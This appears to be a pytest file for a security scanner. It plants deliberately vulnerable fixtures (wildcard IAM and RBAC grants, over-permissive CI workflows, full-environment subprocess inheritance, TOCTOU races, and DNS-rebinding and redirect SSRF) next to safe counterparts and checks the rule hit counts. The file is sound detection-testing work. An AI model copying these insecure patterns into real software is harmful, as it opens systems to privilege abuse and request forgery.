    """CFG-IAM-001 catches wildcard Allow in JSON/YAML/K8s/Terraform and ignores Deny and scoped Allow."""
    vuln = _mk_repo(tmp_path, "iam_vuln")
    (vuln / "policy.json").write_text(
        json.dumps(
            {
                "Version": "2012-10-17",
                "Statement": [
                    {"Effect": "Allow", "Action": "*", "Resource": "*"},
                    {"Effect": "Allow", "Action": ["iam:*"], "Resource": "*"},
                    {"Effect": "Allow", "Action": ["s3:*", "*"], "Resource": "arn:aws:s3:::b/*"},
                ],
            }
        ),
        encoding="utf-8",
    )
    (vuln / "iam.yaml").write_text(
        textwrap.dedent(
            """\
            Statements:
              - Effect: Allow
                Action:
                  - "*"
                Resource: "*"
            """
        ),
        encoding="utf-8",
    )
    (vuln / "rbac.yml").write_text(
        textwrap.dedent(
            """\
            apiVersion: rbac.authorization.k8s.io/v1
            kind: ClusterRole
            metadata:
              name: admin-all
            rules:
              - apiGroups: ["*"]
                resources: ["*"]
                verbs: ["*"]
            """
        ),
        encoding="utf-8",
    )
    (vuln / "iam.tf").write_text(
        textwrap.dedent(
            """\
            data "aws_iam_policy_document" "admin" {
              statement {
                actions   = ["*"]
                resources = ["*"]
              }
            }
            """
        ),
        encoding="utf-8",
    )

    rep_vuln = evaluate_repository(vuln, no_external_sast=True)
    iam_hits = [f for f in rep_vuln.findings if f.rule_id == "CFG-IAM-001"]
    assert len(iam_hits) == 6

    # Benign negative controls: Effect: Deny, scoped s3:GetObject, scoped K8s Role, Terraform Deny
    safe = _mk_repo(tmp_path, "iam_safe")
    (safe / "policy.json").write_text(
        json.dumps(
            {
                "Statement": [
                    {"Effect": "Deny", "Action": "*", "Resource": "*"},
                    {
                        "Effect": "Allow",
                        "Action": ["s3:GetObject"],
                        "Resource": "arn:aws:s3:::my-bucket/public/*",
                    },
                ]
            }
        ),
        encoding="utf-8",
    )
    (safe / "rbac.yml").write_text(
        textwrap.dedent(
            """\
            apiVersion: rbac.authorization.k8s.io/v1
            kind: Role
            metadata:
              name: pod-reader
            rules:
              - apiGroups: [""]
                resources: ["pods"]
                verbs: ["get", "list"]
            """
        ),
        encoding="utf-8",
    )
    (safe / "iam.tf").write_text(
        textwrap.dedent(
            """\
            data "aws_iam_policy_document" "safe" {
              statement {
                effect    = "Deny"
                actions   = ["*"]
                resources = ["*"]
              }
              statement {
                effect    = "Allow"
                actions   = ["s3:GetObject"]
                resources = ["arn:aws:s3:::my-bucket/public/*"]
              }
            }
            """
        ),
        encoding="utf-8",
    )
    rep_safe = evaluate_repository(safe, no_external_sast=True)
    assert [f for f in rep_safe.findings if f.rule_id == "CFG-IAM-001"] == []


def test_class4_ci_perm_001_inline_pr_target_and_codeql(tmp_path: pathlib.Path) -> None:
    """CI-PERM-001 catches inline write mappings and unguarded pull_request_target while keeping CodeQL clean."""
    repo = _mk_repo(tmp_path, "ci_perm_repo")
    wf_dir = repo / ".github" / "workflows"
    wf_dir.mkdir(parents=True)

    (wf_dir / "inline_bad.yml").write_text(
        textwrap.dedent(
            """\
            name: inline-bad
            on: [pull_request]
            permissions: { contents: write, packages: write }
            jobs:
              build:
                runs-on: ubuntu-latest
                steps:
                  - run: echo hi
            """
        ),
        encoding="utf-8",
    )
    (wf_dir / "prt_missing_perms.yml").write_text(
        textwrap.dedent(
            """\
            name: prt-bad
            on:
              pull_request_target:
            jobs:
              label:
                runs-on: ubuntu-latest
                steps:
                  - run: echo hi
            """
        ),
        encoding="utf-8",
    )
    (wf_dir / "codeql.yml").write_text(
        textwrap.dedent(
            """\
            name: CodeQL
            on:
              pull_request:
                branches: [main]
            jobs:
              analyze:
                runs-on: ubuntu-latest
                permissions:
                  actions: read
                  contents: read
                  security-events: write
                steps:
                  - uses: github/codeql-action/analyze@v3
            """
        ),
        encoding="utf-8",
    )
    (wf_dir / "safe_inline.yml").write_text(
        textwrap.dedent(
            """\
            name: safe-inline
            on:
              pull_request:
            permissions: { contents: read }
            jobs:
              test:
                runs-on: ubuntu-latest
                steps:
                  - run: echo ok
            """
        ),
        encoding="utf-8",
    )

    # Safe SHA-pinned reusable security workflow caller granting security-events: write on pull_request
    (wf_dir / "reusable_caller.yml").write_text(
        textwrap.dedent(
            """\
            name: ci
            on:
              pull_request:
            permissions:
              contents: read
            jobs:
              security:
                uses: org/repo/.github/workflows/reusable-security.yml@1111111111111111111111111111111111111111
                permissions:
                  actions: read
                  contents: read
                  security-events: write
            """
        ),
        encoding="utf-8",
    )

    rep = evaluate_repository(repo, no_external_sast=True)
    perm_hits = [f for f in rep.findings if f.rule_id == "CI-PERM-001"]
    hit_paths = {f.path for f in perm_hits}
    assert len(perm_hits) == 3  # contents: write + packages: write in inline_bad.yml, missing perms in prt_missing_perms.yml
    assert ".github/workflows/inline_bad.yml" in hit_paths
    assert ".github/workflows/prt_missing_perms.yml" in hit_paths
    assert ".github/workflows/codeql.yml" not in hit_paths
    assert ".github/workflows/safe_inline.yml" not in hit_paths
    assert ".github/workflows/reusable_caller.yml" not in hit_paths


def test_class4_py_env_001_positive_bypass_and_negative(tmp_path: pathlib.Path) -> None:
    """PY-ENV-001 flags full os.environ inheritance in external/dynamic subprocesses while allowing allowlisted env."""
    vuln = _mk_py_repo(
        tmp_path,
        "env_vuln",
        {
            "src/app.py": """\
                import os
                from os import environ
                import subprocess

                def bad(repo_url: str, dest: str, repo_dir: str, cmd: list[str]):
                    subprocess.run(["git", "clone", repo_url, dest], env=os.environ)
                    subprocess.run(cmd, env={**os.environ, "GIT_TERMINAL_PROMPT": "0"})
                    env = os.environ.copy()
                    subprocess.Popen(["npm", "install"], cwd=repo_dir, env=env)
                    e = dict(environ)
                    subprocess.run(["git", "fetch"], env=e)
                    subprocess.run(["make"], env=os.environ | {"FOO": "1"})
            """,
        },
    )
    rep_vuln = evaluate_repository(vuln, no_external_sast=True)
    assert len([f for f in rep_vuln.findings if f.rule_id == "PY-ENV-001"]) == 5

    safe = _mk_py_repo(
        tmp_path,
        "env_safe",
        {
            "src/app.py": """\
                import os
                import subprocess

                def safe_git_env(base: dict[str, str]) -> dict[str, str]:
                    return {"PATH": base.get("PATH", ""), "GIT_TERMINAL_PROMPT": "0"}

                def good(url: str, dest: str, cmd: list[str]):
                    subprocess.run(
                        ["git", "clone", url, dest],
                        env={"PATH": os.environ.get("PATH", ""), "GIT_TERMINAL_PROMPT": "0"},
                    )
                    safe_env = {k: os.environ[k] for k in ("PATH", "HOME") if k in os.environ}
                    subprocess.run(cmd, env=safe_env)
                    subprocess.run(["git", "status"], env=safe_git_env(dict(os.environ)))
            """,
        },
    )
    rep_safe = evaluate_repository(safe, no_external_sast=True)
    assert [f for f in rep_safe.findings if f.rule_id == "PY-ENV-001"] == []

    bench = _mk_py_repo(
        tmp_path,
        "env_bench",
        {
            "benchmarks/compile_profile.py": """\
                import os
                import subprocess

                def run_bench(cmd):
                    env = os.environ.copy()
                    env.setdefault("RUST_LOG", "warn")
                    subprocess.run(cmd, env=env, check=True)
            """,
        },
    )
    rep_bench = evaluate_repository(bench, no_external_sast=True)
    bench_hits = [f for f in rep_bench.findings if f.rule_id == "PY-ENV-001"]
    assert len(bench_hits) == 1
    assert bench_hits[0].severity == "LOW"
    assert bench_hits[0].context == "docs/tooling"


# =============================================================================
# Class 5: Time-of-Check / Time-of-Use & Indirection
# =============================================================================


def test_class5_py_toctou_001_positive_bypass_and_negative(tmp_path: pathlib.Path) -> None:
    """PY-TOCTOU-001 catches check-before-use file races (including aliases) while allowing O_NOFOLLOW, EAFP, and post-use cleanup."""
    vuln = _mk_py_repo(
        tmp_path,
        "toctou_vuln",
        {
            "src/app.py": """\
                import os
                from os.path import isfile
                from pathlib import Path

                def t1(p: Path) -> str:
                    if p.is_file():
                        return p.read_text()
                    return ""

                def t2(path: str) -> str:
                    if os.path.exists(path):
                        with open(path) as f:
                            return f.read()
                    return ""

                def t3(p: Path, data: str) -> None:
                    if p.exists():
                        p.write_text(data)

                def t4(p: Path):
                    p_ok = p.is_file()
                    if p_ok:
                        return open(p)
                    return None

                def t5(f: str):
                    if isfile(f):
                        return open(f, "rb")
                    return None

                def t6(p: Path):
                    alias = p
                    if p.exists():
                        return alias.open()
                    return None
            """,
        },
    )
    rep_vuln = evaluate_repository(vuln, no_external_sast=True)
    assert len([f for f in rep_vuln.findings if f.rule_id == "PY-TOCTOU-001"]) == 6

    safe = _mk_py_repo(
        tmp_path,
        "toctou_safe",
        {
            "src/app.py": """\
                import os
                from pathlib import Path

                def safe_nofollow(path: str) -> str:
                    fd = os.open(path, os.O_RDONLY | os.O_NOFOLLOW)
                    with os.fdopen(fd, "r") as f:
                        return f.read()

                def safe_eafp(path: str) -> str:
                    try:
                        with open(path) as f:
                            return f.read()
                    except FileNotFoundError:
                        return ""

                def safe_post_cleanup(target_file: Path, data: str) -> None:
                    try:
                        target_file.write_text(data)
                    finally:
                        if target_file.exists() and not target_file.is_symlink():
                            target_file.unlink()

                def safe_different_targets(a: Path, b: Path) -> str:
                    if a.exists():
                        return b.read_text()
                    return ""
            """,
        },
    )
    rep_safe = evaluate_repository(safe, no_external_sast=True)
    assert [f for f in rep_safe.findings if f.rule_id == "PY-TOCTOU-001"] == []


def test_class5_py_ssrf_002_dns_rebinding_toctou(tmp_path: pathlib.Path) -> None:
    """PY-SSRF-002 catches pre-resolution DNS checks before re-resolving HTTP clients while allowing getpeername/static allowlists."""
    vuln = _mk_py_repo(
        tmp_path,
        "ssrf2_vuln",
        {
            "src/app.py": """\
                import ipaddress
                import socket
                from socket import getaddrinfo as gai
                import urllib.request
                import httpx
                import requests

                def v1(host: str, url: str):
                    ip = socket.gethostbyname(host)
                    assert not ipaddress.ip_address(ip).is_private
                    return requests.get(url, allow_redirects=False, timeout=5)

                def v2(host: str, url: str):
                    _ = socket.getaddrinfo(host, 443)
                    return urllib.request.urlopen(url, timeout=5)

                def v3(h: str, url: str):
                    gai(h, 80)
                    return httpx.get(url, timeout=5)
            """,
        },
    )
    rep_vuln = evaluate_repository(vuln, no_external_sast=True)
    assert len([f for f in rep_vuln.findings if f.rule_id == "PY-SSRF-002"]) == 3

    safe = _mk_py_repo(
        tmp_path,
        "ssrf2_safe",
        {
            "src/app.py": """\
                import http.client
                import ipaddress
                import socket
                import ssl
                from urllib.parse import urlparse
                import requests

                ALLOWED_HOSTS = frozenset({"api.example.com"})

                def safe_peername(host: str):
                    _ = socket.getaddrinfo(host, 443)
                    conn = http.client.HTTPSConnection(host, timeout=5)
                    conn.connect()
                    peer_ip = conn.sock.getpeername()[0]
                    assert not ipaddress.ip_address(peer_ip).is_private
                    conn.request("GET", "/")
                    return conn.getresponse()

                def safe_allowlist(url: str):
                    parsed = urlparse(url)
                    if parsed.scheme != "https" or parsed.hostname not in ALLOWED_HOSTS:
                        raise ValueError("blocked")
                    return requests.get(url, timeout=5)

                def safe_pinned(host: str, validated_ip: str):
                    _ = socket.getaddrinfo(host, 443)
                    sock = socket.create_connection((validated_ip, 443), timeout=5)
                    ctx = ssl.create_default_context()
                    return ctx.wrap_socket(sock, server_hostname=host)
            """,
        },
    )
    rep_safe = evaluate_repository(safe, no_external_sast=True)
    assert [f for f in rep_safe.findings if f.rule_id == "PY-SSRF-002"] == []


def test_class5_py_ssrf_003_redirect_chain_bypass(tmp_path: pathlib.Path) -> None:
    """PY-SSRF-003 catches redirect-following SSRF bypasses and unvalidated redirect loops while allowing safe handlers."""
    vuln = _mk_py_repo(
        tmp_path,
        "ssrf3_vuln",
        {
            "src/app.py": """\
                import http.client
                import ipaddress
                from urllib.parse import urljoin, urlparse
                import urllib.request
                from urllib.request import urlopen as uo
                import httpx
                import requests

                def r1(url: str):
                    return requests.get(url, allow_redirects=True, timeout=5)

                def r2(url: str):
                    return httpx.get(url, follow_redirects=True, timeout=5)

                def r3(url: str):
                    s = requests.Session()
                    return s.get(url, allow_redirects=True, timeout=5)

                def r4(url: str, ip: str):
                    parsed = urlparse(url)
                    if parsed.scheme != "https" or ipaddress.ip_address(ip).is_private:
                        raise ValueError("blocked")
                    return requests.get(url, timeout=5)

                def r5(url: str, ip: str):
                    parsed = urlparse(url)
                    if parsed.scheme != "https" or ipaddress.ip_address(ip).is_private:
                        raise ValueError("blocked")
                    return uo(url, timeout=5)

                def r6_loop(host: str):
                    cur = f"https://{host}/start"
                    for _ in range(3):
                        conn = http.client.HTTPSConnection(urlparse(cur).hostname, timeout=5)
                        conn.request("GET", "/")
                        resp = conn.getresponse()
                        loc = resp.getheader("Location")
                        if not loc:
                            return resp.read()
                        cur = urljoin(cur, loc)
                    return b""
            """,
        },
    )
    rep_vuln = evaluate_repository(vuln, no_external_sast=True)
    assert len([f for f in rep_vuln.findings if f.rule_id == "PY-SSRF-003"]) == 6

    safe = _mk_py_repo(
        tmp_path,
        "ssrf3_safe",
        {
            "src/app.py": """\
                import http.client
                import ipaddress
                from urllib.parse import urljoin, urlparse
                import httpx
                import requests

                ALLOWED_HOSTS = frozenset({"api.example.com"})

                def s1(url: str, ip: str):
                    parsed = urlparse(url)
                    if parsed.scheme != "https" or ipaddress.ip_address(ip).is_private:
                        raise ValueError("blocked")
                    return requests.get(url, allow_redirects=False, timeout=5)

                def s2(url: str):
                    return httpx.get(url, timeout=5)

                def s3_static():
                    return requests.get("https://example.com", timeout=5)

                def s4_allowlist(url: str):
                    parsed = urlparse(url)
                    if parsed.scheme != "https" or parsed.hostname not in ALLOWED_HOSTS:
                        raise ValueError("blocked")
                    return requests.get(url, timeout=5)

                def s5_validated_loop(url: str):
                    cur = url
                    for _ in range(3):
                        parsed = urlparse(cur)
                        if parsed.scheme != "https" or parsed.hostname not in ALLOWED_HOSTS:
                            raise ValueError("blocked")
                        conn = http.client.HTTPSConnection(parsed.hostname, timeout=5)
                        conn.request("GET", "/")
                        resp = conn.getresponse()
                        loc = resp.getheader("Location")
                        if not loc:
                            return resp.read()
                        cur = urljoin(cur, loc)
                    return b""
            """,
        },
    )
    rep_safe = evaluate_repository(safe, no_external_sast=True)
    assert [f for f in rep_safe.findings if f.rule_id == "PY-SSRF-003"] == []


# =============================================================================
# Catalog & CLI `explain` Coverage
# =============================================================================


@pytest.mark.parametrize("rule_id", ALL_NEW_AND_UPGRADED_RULES)
def test_explain_cli_documents_all_new_and_upgraded_rules(rule_id: str, capsys) -> None:
    """`ai-sec-gate explain <RULE_ID>` succeeds and prints CWE/OWASP metadata for every v1.4.0 rule."""
    capsys.readouterr()
    assert main(["explain", rule_id]) == 0
    out = capsys.readouterr().out
    assert rule_id in out
    assert "CWE-" in out


def test_cfg_git_001_allows_dev_null_hookspath(tmp_path: pathlib.Path) -> None:
    """`core.hooksPath = /dev/null` disables hooks and must not trigger CFG-GIT-001 (e.g. safe remote clones)."""
    repo = _mk_repo(tmp_path, "safe_dev_null_hooks")
    git_dir = repo / ".git"
    git_dir.mkdir()
    (git_dir / "config").write_text("[core]\n\thooksPath = /dev/null\n", encoding="utf-8")
    rep = evaluate_repository(repo, no_external_sast=True)
    assert [f for f in rep.findings if f.rule_id == "CFG-GIT-001"] == []


def test_prover_switches_to_work_branch_for_main_branch_guard_hooks(tmp_path: pathlib.Path) -> None:
    """`--prove` checks out a throwaway work branch so hooks blocking commits on `main` still pass clean-control."""
    import subprocess
    from ai_sec_gate.prover import run_active_probes
    from ai_sec_gate.safety import safe_git_env

    repo = _mk_repo(tmp_path, "main_guard_repo")
    env = safe_git_env()
    env["GIT_AUTHOR_NAME"] = "ci"
    env["GIT_COMMITTER_NAME"] = "ci"
    env["GIT_AUTHOR_EMAIL"] = "ci@example.invalid"
    env["GIT_COMMITTER_EMAIL"] = "ci@example.invalid"

    subprocess.run(["git", "init", "-q", "-b", "main", str(repo)], check=True, env=env)
    hooks = repo / ".githooks"
    hooks.mkdir()
    pre = hooks / "pre-commit"
    pre.write_text(
        "#!/bin/sh\n"
        "branch=$(git symbolic-ref --quiet --short HEAD 2>/dev/null || true)\n"
        'if [ "$branch" = main ]; then echo "Commit on a work branch" >&2; exit 1; fi\n'
        "if git diff --cached | grep -q 'md5'; then exit 1; fi\n"
        "exit 0\n",
        encoding="utf-8",
    )
    pre.chmod(0o755)
    (repo / "app.py").write_text("X = 1\n", encoding="utf-8")
    subprocess.run(["git", "-C", str(repo), "add", "."], check=True, env=env)
    subprocess.run(["git", "-C", str(repo), "commit", "-q", "-m", "chore: init"], check=True, env=env)

    probes = run_active_probes(
        repo,
        {"probes": [{"id": "weak-hash", "description": "Blocks weak hash", "rel_path": "probe.py", "kind": "python_md5"}]},
    )
    assert len(probes) == 1
    assert probes[0].probe_id == "weak-hash"
    assert probes[0].blocked is True
